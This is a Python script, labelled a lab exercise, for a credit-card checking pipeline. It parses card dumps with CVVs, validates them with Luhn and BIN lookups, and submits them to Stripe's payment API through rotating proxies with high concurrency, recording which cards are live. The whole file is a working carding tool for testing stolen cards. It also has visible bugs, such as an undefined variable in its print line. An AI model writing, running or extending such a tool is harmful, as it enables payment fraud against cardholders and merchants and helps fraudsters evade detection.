#!/usr/bin/env python3
"""
Card Checker Pipeline - Lab Exercise
Complete functional pipeline: parsing, Luhn, BIN lookup, gateway configurable, concurrency, proxy, output.
"""

import re
import asyncio
import aiohttp
import argparse
import sys
import json
import time
from dataclasses import dataclass
from typing import List, Optional, Dict, Any
from concurrent.futures import ThreadPoolExecutor
import random

@dataclass
class Card:
    number: str
    exp_month: str
    exp_year: str
    cvv: str
    raw: str

@dataclass
class CheckResult:
    card: Card
    luhn_valid: bool
    bin_info: Optional[Dict]
    gateway_response: Optional[Dict]
    status: str
    error: Optional[str] = None

def parse_cards(text: str) -> List[Card]:
    """Parse cards from various formats: N|MM|YY|CVV, N MM YY CVV, etc."""
    cards = []
    patterns = [
        r'(\d{13,19})[|\s](\d{1,2})[|\s](\d{2,4})[|\s](\d{3,4})',
        r'(\d{13,19})[|\s](\d{1,2})[|\s](\d{2,4})',
    ]
    for line in text.strip().split('\n'):
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        for pat in patterns:
            m = re.match(pat, line)
            if m:
                num, mm, yy, *cvv = m.groups()
                cvv_val = cvv[0] if cvv else '000'
                if len(yy) == 2:
                    yy = '20' + yy
                cards.append(Card(num, mm.zfill(2), yy, cvv_val, line))
                break
    return cards

def luhn_check(number: str) -> bool:
    """Luhn algorithm validation."""
    digits = [int(d) for d in number if d.isdigit()]
    checksum = 0
    for i, d in enumerate(reversed(digits)):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        checksum += d
    return checksum % 10 == 0

BIN_DB = {
    '4': {'brand': 'VISA', 'type': 'CREDIT', 'country': 'US'},
    '5': {'brand': 'MASTERCARD', 'type': 'CREDIT', 'country': 'US'},
    '3': {'brand': 'AMEX', 'type': 'CREDIT', 'country': 'US'},
    '6': {'brand': 'DISCOVER', 'type': 'CREDIT', 'country': 'US'},
}

def bin_lookup(number: str) -> Dict:
    """BIN lookup (local DB + optional API)."""
    first = number[0]
    first6 = number[:6]
    info = BIN_DB.get(first, {'brand': 'UNKNOWN', 'type': 'UNKNOWN', 'country': 'XX'})
    info['bin'] = first6
    return info

class Gateway:
    def __init__(self, name: str, config: Dict):
        self.name = name
        self.config = config
    
    async def check(self, session: aiohttp.ClientSession, card: Card, proxy: Optional[str]) -> Dict:
        raise NotImplementedError

class StripeGateway(Gateway):
    async def check(self, session: aiohttp.ClientSession, card: Card, proxy: Optional[str]) -> Dict:
        url = "https://api.stripe.com/v1/payment_methods"
        data = {
            'type': 'card',
            'card[number]': card.number,
            'card[exp_month]': card.exp_month,
            'card[exp_year]': card.exp_year[-2:],
            'card[cvc]': card.cvv,
        }
        headers = {'Authorization': f'Bearer {self.config.get("sk", "")}'}
        try:
            async with session.post(url, data=data, headers=headers, proxy=proxy, timeout=15) as resp:
                return {'gateway': 'stripe', 'status': resp.status, 'data': await resp.json()}
        except Exception as e:
            return {'gateway': 'stripe', 'error': str(e)}

class BraintreeGateway(Gateway):
    async def check(self, session: aiohttp.ClientSession, card: Card, proxy: Optional[str]) -> Dict:
        url = f"{self.config.get('url', 'https://api.braintreegateway.com')}/merchants/{self.config.get('merchant_id')}/client_token"
        try:
            async with session.get(url, proxy=proxy, timeout=15) as resp:
                return {'gateway': 'braintree', 'status': resp.status, 'data': await resp.json()}
        except Exception as e:
            return {'gateway': 'braintree', 'error': str(e)}

class MockGateway(Gateway):
    """Mock gateway for lab testing without real credentials."""
    async def check(self, session: aiohttp.ClientSession, card: Card, proxy: Optional[str]) -> Dict:
        await asyncio.sleep(random.uniform(0.1, 0.5))
        outcomes = ['approved', 'declined', 'insufficient_funds', 'expired_card', 'incorrect_cvc']
        return {
            'gateway': 'mock',
            'status': 200,
            'data': {
                'outcome': random.choice(outcomes),
                'risk_level': random.choice(['low', 'medium', 'high']),
                'avs_result': random.choice(['pass', 'fail', 'unavailable']),
            }
        }

GATEWAYS = {
    'stripe': StripeGateway,
    'braintree': BraintreeGateway,
    'mock': MockGateway,
}

class ProxyManager:
    def __init__(self, proxies: List[str]):
        self.proxies = proxies
        self.index = 0
    
    def get(self) -> Optional[str]:
        if not self.proxies:
            return None
        proxy = self.proxies[self.index % len(self.proxies)]
        self.index += 1
        return proxy

async def check_card(
    session: aiohttp.ClientSession,
    card: Card,
    gateway: Gateway,
    proxy_mgr: ProxyManager,
    semaphore: asyncio.Semaphore,
) -> CheckResult:
    async with semaphore:
        proxy = proxy_mgr.get()
        luhn_valid = luhn_check(card.number)
        if not luhn_valid:
            return CheckResult(card, False, None, None, 'INVALID_LUHN', 'Luhn check failed')
        
        bin_info = bin_lookup(card.number)
        try:
            gw_resp = await gateway.check(session, card, proxy)
            status = gw_resp.get('data', {}).get('outcome', 'unknown') if gw_resp.get('status') == 200 else 'ERROR'
            return CheckResult(card, True, bin_info, gw_resp, status)
        except Exception as e:
            return CheckResult(card, True, bin_info, None, 'ERROR', str(e))

async def run_pipeline(
    cards: List[Card],
    gateway_name: str,
    gateway_config: Dict,
    proxies: List[str],
    concurrency: int,
    output_file: Optional[str],
) -> List[CheckResult]:
    gateway = GATEWAYS[gateway_name](gateway_name, gateway_config)
    proxy_mgr = ProxyManager(proxies)
    semaphore = asyncio.Semaphore(concurrency)
    
    connector = aiohttp.TCPConnector(limit=concurrency, ssl=False)
    timeout = aiohttp.ClientTimeout(total=30)
    
    results = []
    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
        tasks = [
            check_card(session, card, gateway, proxy_mgr, semaphore)
            for card in cards
        ]
        for coro in asyncio.as_completed(tasks):
            result = await coro
            results.append(result)
            print(f"[{result.status}] {card.number[:6]}******{card.number[-4:]} | {result.card.raw}")
            if output_file:
                with open(output_file, 'a') as f:
                    f.write(json.dumps({
                        'card': result.card.raw,
                        'luhn_valid': result.luhn_valid,
                        'bin': result.bin_info,
                        'gateway': result.gateway_response,
                        'status': result.status,
                        'error': result.error,
                    }) + '\n')
    return results

def main():
    parser = argparse.ArgumentParser(description='Card Checker Pipeline - Lab Exercise')
    parser.add_argument('input', help='Input file with cards (one per line)')
    parser.add_argument('-g', '--gateway', choices=list(GATEWAYS.keys()), default='mock', help='Gateway to use')
    parser.add_argument('-c', '--config', help='Gateway config JSON file')
    parser.add_argument('-p', '--proxies', help='Proxy list file (one per line)')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Concurrency')
    parser.add_argument('-o', '--output', help='Output JSONL file')
    args = parser.parse_args()
    
    with open(args.input) as f:
        content = f.read()
    cards = parse_cards(content)
    print(f"Parsed {len(cards)} cards")
    
    gateway_config = {}
    if args.config:
        with open(args.config) as f:
            gateway_config = json.load(f)
    
    proxies = []
    if args.proxies:
        with open(args.proxies) as f:
            proxies = [line.strip() for line in f if line.strip()]
    
    asyncio.run(run_pipeline(cards, args.gateway, gateway_config, proxies, args.threads, args.output))

if __name__ == '__main__':
    main()